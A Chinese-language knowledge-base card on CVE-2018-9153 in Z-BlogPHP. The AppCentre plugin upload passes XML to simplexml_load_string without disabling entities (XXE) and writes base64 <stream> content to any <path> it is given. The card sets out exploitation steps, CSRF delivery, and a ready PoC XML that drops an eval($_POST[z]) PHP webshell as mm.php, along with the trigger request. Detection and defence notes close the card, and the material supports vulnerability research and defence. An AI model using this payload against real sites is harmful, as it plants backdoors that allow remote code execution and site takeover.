---
id: web-generic-file-upload-zblog-zba-plugin-unpack-xxe-xml-stream-write-webshell
title: Z-BlogPHP App Centre 上传 zba 插件包：App::UnPack() 直接 simplexml_load_string（XXE）并按 XML `<file><path>`+base64 `<stream>` 任意写文件落 PHP 后门（CVE-2018-9153）
type: scenario
domain: web
path: web/generic/file-upload
technique: zblog-zba-plugin-unpack-xml-path-stream-arbitrary-write
tags:
- php
- zblog
- cve-2018-9153
- file-upload
- zba
- xml
- xxe
- arbitrary-file-write
- webshell
- csrf
cve:
- CVE-2018-9153
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:45:56+08:00'
  notes: 已对照原文与图 18/19/20/21/22 核对：app_upload.php 先 CheckRights(root)/CheckPlugin(AppCentre)，file_get_contents(tmp_name) 后交 App::UnPack；UnPack 第 494-541 行 gzip 魔数(31/139) gzdecode、503 行 simplexml_load_string 未禁外部实体(XXE)、version=php 校验、type 取属性而 XML 的 type 子元素被忽略、id 建目录、folder/file 遍历 base64_decode(stream) 后 @file_put_contents(dir.path)+chmod 0755 等细节与图 20 代码一致；payload XML 与 base64 解码内容 <?php eval($_POST[z]);?> 及 mm.php 落盘(图 21/22)一致；无 affected_versions 原文明示版本，未设置。dedup 唯一 duplicate 为卡片自身，无同链重卡。未在本地复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-zblog-zba-plugin-unpack-xxe-xml-stream-write-webshell/
draft: false
kb_aliases:
- CVE-2018-9153
- Z-Blog 插件上传 getshell
- Z-BlogPHP zba 上传
- App::UnPack 任意文件写入
- zba 插件包 XML 写入
- Z-BlogPHP App 上传 XXE
---

## 一句话结论

Z-BlogPHP 后台 App Centre 的插件管理中提供"本地上传并安装插件 zba 文件"（`app_upload.php`）：上传内容被原样交给 `App::UnPack($xml)`，其中 `simplexml_load_string($xml)` 未禁外部实体（XXE）；随后遍历 XML 里的 `<file>` 节点，把 `<stream>` 的 base64 内容 `file_put_contents` 到 `zb_users/<type>/` 拼上 `<path>` 的位置——构造一个 `<plugin version="php">` + `<file><path>./plugin/AppCentre/mm.php</path><stream>base64(<?php eval($_POST[z]);?>)</stream></file>` 的包上传即落 PHP 后门（CVE-2018-9153），接口同时带 CSRF。

## 原理

- **入口**：后台「插件管理」页的上传表单（"本地上传并安装插件zba文件" → `app_upload.php`）。代码（原文截图，`/zb_system/function/lib/app.php`）：
  ```php
  $xml = file_get_contents($tmp_name);
  if (App::UnPack($xml)) { ... '上传APP解压成功！' ... } else { ... }
  ```
  `app_upload.php` 先做 `CheckRights('root')`、`CheckPlugin('AppCentre')` 管理员校验，然后对所有上传文件调用 `App::UnPack`。
- **App::UnPack（app.php 约 494-541 行）**：
  1. 读前两字节，若是 gzip 魔数（`ord($xml[0])==31 && ord($xml[1])==139`）先 `gzdecode`；
  2. **`$xml = simplexml_load_string($xml);`**（约 503 行）——未设 `LIBXML_NOENT`/禁用实体的任何保护 → XXE（原文：作者复现成功，未申请 CVE）；
  3. 要求根元素属性 `version` 为 `php`：`if ($xml['version'] != 'php') return false;`
  4. `$type = $xml['type'];`（取根元素 `type` **属性**）、`$id = $xml->id;`（子元素）、`$dir = $zbp->path . 'zb_users/' . $type . '/';`
  5. 递归 `mkdir($dir . $id . '/', 0755, true)`；`foreach ($xml->folder as $folder)` 按 `<folder><path>` 建目录；
  6. **`foreach ($xml->file as $file) { $s = base64_decode($file->stream); $f = $dir . $file->path; @file_put_contents($f, $s); @chmod($f, 0755); }`**（约 529-536 行）——文件内容来自 `<stream>`（base64），落盘路径 = `$dir . $file->path`，无任何扩展名/路径过滤 → 任意文件写入。
- **路径拼接细节**：原文 payload 未设置根元素 `type` 属性，`$type` 为空 → `$dir` 为 `.../zb_users//`；`<path>./plugin/AppCentre/mm.php</path>` 拼上去是 `.../zb_users//./plugin/AppCentre/mm.php`，经路径规范化等于 `zb_users/plugin/AppCentre/mm.php`（也可在 `<plugin type="plugin" ...>` 显式给属性，再按 `./AppCentre/xx.php` 写）。
- **结果**：上传后 `zb_users/plugin/AppCentre/mm.php` 内容为 `<?php eval($_POST[z]);?>`（原文截图），直接访问即后门。
- **CSRF**：`app_upload.php` 同样无 CSRF 保护（原文："这个接口也有 CSRF"），管理员被诱导提交即可。

## 触发条件

- 目标 Z-BlogPHP 安装有 AppCentre 插件，管理员已登录后台（接口有 `CheckRights('root')` 与 `CheckPlugin('AppCentre')` 检查）。
- 攻击者能把一个自定义 zba（XML，或 gzip 压过的 XML）作为"插件文件"提交到 `app_upload.php`，或经 CSRF 让管理员浏览器提交。
- 目标目录 `zb_users/...` 对 Web 进程可写（插件安装目录天然可写）。

## 利用步骤

1. 构造 zba 内容（原文 payload，纯文本 XML）：
   ```xml
   <?xml version="1.0" encoding="utf-8"?>
   <plugin version="php">
   <id>hehe</id>
   <type>plugin</type>
   <file>
     <path>./plugin/AppCentre/mm.php</path>
     <stream>PD9waHAgZXZhbCgkX1BPU1Rbel0pOz8+</stream>
   </file>
   </plugin>
   ```
   `<stream>` 是 `<?php eval($_POST[z]);?>` 的 base64。
2. 管理员会话下在「插件管理」上传该 zba（或 CSRF 提交到 `app_upload.php`）。
3. `App::UnPack` 校验 `version=php` 通过，建目录 `zb_users/hehe/`（`$id`），随后把 base64 解码内容写入 `zb_users/plugin/AppCentre/mm.php` 并 chmod 0755。
4. 访问 `/zb_users/plugin/AppCentre/mm.php`，POST `z=...</POST>` 即执行任意 PHP 代码。
5. XXE 路径：同一 `simplexml_load_string($xml)`（503 行）可带外部实体（原文作者复现成功但未继续申请 CVE）。

## PoC

```xml
<?xml version="1.0" encoding="utf-8"?>
<plugin version="php">
<id>hehe</id>
<type>plugin</type>
<file>
  <path>./plugin/AppCentre/mm.php</path>
  <stream>PD9waHAgZXZhbCgkX1BPU1Rbel0pOz8+</stream>
</file>
</plugin>
```

```text
# <stream> base64 解码 => <?php eval($_POST[z]);?>
# 上传后落盘：zb_users/plugin/AppCentre/mm.php（原文截图：mm.php 内容 <?php eval($_POST[z]);?>）
# 触发：POST /zb_users/plugin/AppCentre/mm.php  z=phpinfo();
```

## 变体与关联

- 同文其它卡：[[web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection]]（CVE-2018-8893 插件 ID 注入 main.php）、[[web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss]]（CVE-2018-9169）、[[web-generic-xss-zblog-csrf-plugin-script-xss-same-origin-ajax-getshell-cleanup-chain]]（组合利用链）。
- 同类「CMS 后台插件/主题包上传 → 解包/清单写 PHP」：[[web-generic-file-upload-emlog-admin-plugin-zip-same-name-php-webshell]]、[[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]]、[[web-generic-file-upload-classcms-downloadclass-url-allowlist-zip-webshell]] 等（web/generic/file-upload 下同族卡）。
- 同函数的 XXE：`simplexml_load_string` 未禁外部实体的通用 XXE 见 web/generic/xxe 下相关卡（如 [[web-php-deserialization-phar-invoke-arbitrary-method-simplexml-xxe]] 之外的 simplexml XXE 系列）。
- 变体：可把 XML gzip 压缩（前两字节 31/139 → `gzdecode`）；`<folder><path>` 可先建目录；`<file><path>` 也可写 `zb_users/plugin/AppCentre/con.php` 等任意可写位置；根元素加 `type` 属性可把 `$dir` 精确指到 `zb_users/plugin/`。

## 检测与防御

- 检测：`app_upload.php` 收到非 ZIP/zba 实际为 XML（`<?xml` 或 gzip 魔数 1f 8b）的"插件包"；`App::UnPack` 出现含 `<!DOCTYPE`/`<!ENTITY` 的 XML；`zb_users/` 下新增非常规目录（如 `hehe/`）或 `.php` 文件内容含 `eval($_POST`；`<stream>` base64 解码含 PHP 代码。
- 防御：`simplexml_load_string` 加 `LIBXML_NONET` 并禁止外部实体（不要 `LIBXML_NOENT`；检查 `DOCTYPE`）；对 `<file><path>`/`<folder><path>` 做白名单规范化（拒绝 `..`、绝对路径，限定在 `zb_users/<type>/<id>/` 下），`<type>` 只允许枚举值；只允许真正的 zip 结构而非裸 XML；`app_upload.php` 加 CSRF Token；升级修复版本。
